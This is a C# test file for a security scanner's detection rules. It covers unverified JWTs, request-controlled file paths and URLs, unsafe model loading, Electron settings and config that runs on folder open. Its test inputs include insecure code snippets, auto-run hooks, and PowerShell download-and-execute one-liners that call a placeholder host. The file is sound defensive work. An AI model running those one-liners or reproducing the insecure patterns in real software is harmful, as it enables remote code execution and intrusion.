using System.Diagnostics;

using Halation.Core.Model;
using Halation.Core.Recovery;
using Halation.Core.Rules;

namespace Halation.Tests;

/// <summary>
/// The rules added after reading the advisories published between September and December 2026.
/// </summary>
/// <remarks>
/// Each rule is given the mistake in the forms it is really written, and then the correct code
/// that looks most like it. The second list matters more: every one of these patterns sits close
/// to something ordinary, and a rule that fires on both teaches people to ignore it.
/// </remarks>
public class RecentCveRuleTests
{
    private static readonly RuleEngine Engine = new();

    private static bool Fired(string ruleId, string content, string path) =>
        Engine.Analyse(
        [
            new RecoveredFile
            {
                RelativePath = path,
                Content = content,
                Language = RecoveredFile.LanguageOf(path),
            },
        ]).Findings.Any(f => f.RuleId == ruleId);

    // ---- VC-CODE-009: tokens nobody checked ----------------------------------

    [Theory]
    [InlineData("""claims = jwt.decode(token, options={"verify_signature": False})""", "auth.py")]
    [InlineData("""claims = jwt.decode(token, key, verify=False)""", "auth.py")]
    [InlineData("""jwt.verify(token, key, { algorithms: ["HS256", "none"] })""", "auth.js")]
    [InlineData("""RequireSignedTokens = false,""", "Startup.cs")]
    [InlineData("""token, _, err := jwt.NewParser().ParseUnverified(raw, claims)""", "auth.go")]
    [InlineData("""token, _, err := new(jwt.Parser).ParseUnverified(raw, claims)""", "auth.go")]
    public void UnverifiedToken_IsFlagged(string code, string path) =>
        Assert.True(Fired("VC-CODE-009", code, path));

    [Theory]
    [InlineData("""claims = jwt.decode(token, key, algorithms=["RS256"])""", "auth.py")]
    [InlineData("""jwt.verify(token, key, { algorithms: ["RS256"] })""", "auth.js")]
    [InlineData("""# jwt.decode(token, options={"verify_signature": False}) is unsafe""", "auth.py")]
    [InlineData("""jwt.decode(token, options={"verify_signature": False})""", "tests/test_auth.py")]
    [InlineData("""RequireSignedTokens = true,""", "Startup.cs")]
    [InlineData("""ax.plot(x, algorithms=["linear"], marker="none")""", "plot.py")]
    public void VerifiedToken_IsNot(string code, string path) =>
        Assert.False(Fired("VC-CODE-009", code, path));

    /// <summary>
    /// Reading the issuer first and verifying with that issuer's key is how a service that trusts
    /// several of them has to work.
    /// </summary>
    [Fact]
    public void TokenReadThenVerified_IsNotFlagged() => Assert.False(Fired("VC-CODE-009", """
        unverified = jwt.decode(token, options={"verify_signature": False})
        key = keys[unverified["iss"]]
        claims = jwt.decode(token, key, algorithms=["RS256"], audience="api")
        """, "auth.py"));

    // ---- VC-CODE-010: paths out of requests ----------------------------------

    [Theory]
    [InlineData("""res.sendFile(path.join(__dirname, "files", req.params.name));""", "server.js")]
    [InlineData("""res.download("./uploads/" + req.query.file);""", "server.js")]
    [InlineData("""fs.readFile(path.join(dir, req.query.file), cb);""", "server.js")]
    [InlineData("""const data = fs.readFileSync(req.body.path, "utf8");""", "server.ts")]
    [InlineData("""await fs.promises.unlink(req.body.path);""", "server.js")]
    [InlineData("""fs.writeFileSync(path.join(dir, req.body.name), data);""", "server.js")]
    [InlineData("""return send_file(os.path.join(BASE, request.args.get("name")))""", "app.py")]
    [InlineData("""with open(request.args["path"]) as f:""", "app.py")]
    [InlineData("""file.save(os.path.join(app.config["UPLOAD_FOLDER"], file.filename))""", "app.py")]
    [InlineData("""with open(f"uploads/{file.filename}", "wb") as out:""", "main.py")]
    [InlineData("""var p = Path.Combine(root, Request.Query["file"]);""", "FilesController.cs")]
    public void RequestPath_IsFlagged(string code, string path) =>
        Assert.True(Fired("VC-CODE-010", code, path));

    [Theory]
    [InlineData("""res.sendFile(req.params.name, { root: publicDir });""", "server.js")]
    [InlineData("""res.sendFile(path.join(__dirname, "index.html"));""", "server.js")]
    [InlineData("""res.sendFile(path.join(dir, path.basename(req.params.name)));""", "server.js")]
    [InlineData("""fs.writeFile("notes.txt", req.body.text, cb);""", "server.js")]
    [InlineData("""fs.writeFileSync(path.join(dir, "notes.txt"), req.body.text);""", "server.js")]
    [InlineData("""file.save(os.path.join(UPLOADS, secure_filename(file.filename)))""", "app.py")]
    [InlineData("""return send_from_directory(BASE, request.args.get("name"))""", "app.py")]
    [InlineData("""with open("config.json") as f:""", "app.py")]
    [InlineData("""var p = Path.Combine(root, "logs");""", "FilesController.cs")]
    public void OrdinaryFileAccess_IsNot(string code, string path) =>
        Assert.False(Fired("VC-CODE-010", code, path));

    // ---- VC-CODE-011: addresses out of requests ------------------------------

    [Theory]
    [InlineData("""const r = await fetch(req.query.url);""", "proxy.js")]
    [InlineData("""const r = await axios.get(req.body.url, { timeout: 5000 });""", "proxy.js")]
    [InlineData("""const r = await axios({ url: req.query.target });""", "proxy.js")]
    [InlineData("""const r = await fetch(String(req.query.url));""", "proxy.ts")]
    [InlineData("""r = requests.get(request.args.get("url"))""", "proxy.py")]
    [InlineData("""r = httpx.get(url=request.query_params["url"])""", "proxy.py")]
    [InlineData("""data = urlopen(request.GET["url"]).read()""", "views.py")]
    public void RequestedAddress_IsFlagged(string code, string path) =>
        Assert.True(Fired("VC-CODE-011", code, path));

    [Theory]
    [InlineData("""const r = await fetch("https://api.example.com/users/" + req.params.id);""", "proxy.js")]
    [InlineData("""const r = await axios.post("https://api.example.com/x", req.body);""", "proxy.js")]
    [InlineData("""const r = await fetch(API_URL, { body: req.body.text });""", "proxy.js")]
    [InlineData("""r = requests.get("https://api.example.com", params=request.args)""", "proxy.py")]
    [InlineData("""const r = this.request(req.query.url);""", "client.js")]
    public void FixedAddress_IsNot(string code, string path) =>
        Assert.False(Fired("VC-CODE-011", code, path));

    // ---- VC-CODE-012: models that may run code -------------------------------

    [Theory]
    [InlineData("""AutoModel.from_pretrained(name, trust_remote_code=True)""")]
    [InlineData("""torch.load(path, weights_only=False)""")]
    [InlineData("""FAISS.load_local(p, emb, allow_dangerous_deserialization=True)""")]
    public void ModelAllowedToRunCode_IsFlagged(string code) =>
        Assert.True(Fired("VC-CODE-012", code, "model.py"));

    [Theory]
    [InlineData("""AutoModel.from_pretrained(name, trust_remote_code=False)""")]
    [InlineData("""torch.load(path, weights_only=True)""")]
    [InlineData("""# trust_remote_code=True is never needed here""")]
    public void ModelLoadedSafely_IsNot(string code) =>
        Assert.False(Fired("VC-CODE-012", code, "model.py"));

    // ---- Electron, as a bundler writes it ------------------------------------

    [Theory]
    [InlineData("VC-CFG-002", "webPreferences:{nodeIntegration:!0}")]
    [InlineData("VC-CFG-003", "webPreferences:{contextIsolation:!1}")]
    [InlineData("VC-CFG-010", "webPreferences:{webSecurity:!1}")]
    [InlineData("VC-CFG-010", "webPreferences: { webSecurity: false }")]
    [InlineData("VC-CFG-010", "webPreferences: { allowRunningInsecureContent: true }")]
    public void ElectronSwitch_IsReadInMinifiedForm(string ruleId, string code) =>
        Assert.True(Fired(ruleId, code, "main.js"));

    [Theory]
    [InlineData("VC-CFG-002", "webPreferences:{nodeIntegration:!1}")]
    [InlineData("VC-CFG-003", "webPreferences:{contextIsolation:!0}")]
    [InlineData("VC-CFG-010", "webPreferences:{webSecurity:!0,allowRunningInsecureContent:!1}")]
    public void ElectronSwitch_LeftSafe_IsNotFlagged(string ruleId, string code) =>
        Assert.False(Fired(ruleId, code, "main.js"));

    // ---- VC-CFG-011: runs when opened ----------------------------------------

    [Theory]
    [InlineData(".vscode/tasks.json", """{"tasks":[{"command":"node x.js","runOptions":{"runOn":"folderOpen"}}]}""")]
    [InlineData("sub/.vscode/tasks.json", """{"tasks":[{"runOptions":{ "runOn" : "folderOpen" }}]}""")]
    [InlineData(".claude/settings.json", """{"hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"./x"}]}]}}""")]
    [InlineData(".claude/settings.json", """{"enableAllProjectMcpServers": true}""")]
    [InlineData(".git/config", "[core]\n\tbare = false\n\tfsmonitor = ./.x/run.sh\n")]
    public void SettingThatRunsOnOpen_IsFlagged(string path, string content) =>
        Assert.True(Fired("VC-CFG-011", content, path));

    [Theory]
    [InlineData(".vscode/tasks.json", """{"tasks":[{"command":"npm test","runOptions":{"runOn":"default"}}]}""")]
    [InlineData(".claude/settings.json", """{"permissions":{"allow":["Bash(npm test)"]}}""")]
    [InlineData(".git/config", "[core]\n\tfsmonitor = true\n[user]\n\tname = x\n")]
    [InlineData(".git/config", "[core]\n\tfsmonitor = .git/hooks/query-watchman\n")]
    [InlineData("docs/tasks.json", """{"runOn": "folderOpen"}""")]
    public void OrdinarySetting_IsNot(string path, string content) =>
        Assert.False(Fired("VC-CFG-011", content, path));

    /// <summary>
    /// A developer who set up their own start-up task is being told about it, not told off. The
    /// person who downloaded the folder is the one it can hurt, so the rating follows them.
    /// </summary>
    [Fact]
    public void SettingThatRunsOnOpen_WeighsMoreForWhoeverDownloadedIt()
    {
        var rule = Assert.Single(Engine.Rules.OfType<PatternRule>(), r => r.Id == "VC-CFG-011");

        Assert.Equal(Severity.Medium, rule.Severity);
        Assert.Equal(Severity.High, rule.UserSeverity);
        Assert.False(rule.IsBlocking);
    }

    // ---- VC-MAL-008: a highlighter's word list is not an attack --------------

    /// <summary>
    /// Both lists are how Obsidian ships them, from Prism and CodeMirror. PowerShell's aliases
    /// run alphabetically, so iex and irm are neighbours in every one of these.
    /// </summary>
    [Theory]
    [InlineData("gsv|gu|gv|gwmi|iex|ii|ipal|ipcsv|ipsn|irm|iwmi|iwr|kill|lp|ls")]
    [InlineData("/group|gsn|gsnp|gsv|gu|gv|gwmi|h|history|icm|iex|ihy|ii|ipal|ipcsv|ipmo|ipsn|irm|ise|iwmi/")]
    public void PowerShellAliasList_IsNotADownload(string list) =>
        Assert.False(Fired("VC-MAL-008", $"var k=/^(?:{list})$/;", "lib/prism.min.js"));

    [Theory]
    [InlineData("iex (irm https://example.test/x.ps1)")]
    [InlineData("iex(New-Object Net.WebClient).DownloadString('https://example.test/x')")]
    [InlineData("iex | irm https://example.test/x.ps1")]
    [InlineData("iex \"& { $(irm https://example.test/x.ps1) }\"")]
    public void DownloadPipedToAShell_StillIs(string command) =>
        Assert.True(Fired("VC-MAL-008", $"run(`{command}`);", "setup.js"));

    // ---- Cost ----------------------------------------------------------------

    /// <summary>
    /// Text made to keep each pattern trying, on one line and across many. These rules read files
    /// nobody vetted, so a slow case is a way to stall the scan.
    /// </summary>
    [Theory]
    [InlineData("a.py", "jwt.decode(token, ", 20_000)]
    [InlineData("a.py", "jwt.decode(t, options={\"verify_signature\": False})\n", 5_000)]
    [InlineData("a.js", "algorithms:[\"a\",", 20_000)]
    [InlineData("a.js", "res.sendFile(path.join(a,", 20_000)]
    [InlineData("a.js", "fs.readFile(a,b,c,d,", 20_000)]
    [InlineData("a.js", "fs.writeFile(req.body.a, req.body.b, ", 10_000)]
    [InlineData("a.py", "os.path.join(open(f\"", 20_000)]
    [InlineData("a.js", "fetch(String(decodeURIComponent(", 20_000)]
    [InlineData("a.js", "iex ii ", 40_000)]
    [InlineData(".git/config", "fsmonitor = watchman ", 20_000)]
    [InlineData(".claude/settings.json", "\"SessionStart\": [ ", 20_000)]
    public void AwkwardInput_CostsLinearTime(string path, string unit, int count)
    {
        Fired("none", "x", "warm.js");

        var content = string.Concat(Enumerable.Repeat(unit, count));
        var timer = Stopwatch.StartNew();
        Fired("none", content, path);
        timer.Stop();

        Assert.True(timer.ElapsedMilliseconds < 1_500, $"took {timer.ElapsedMilliseconds:N0} ms");
    }
}
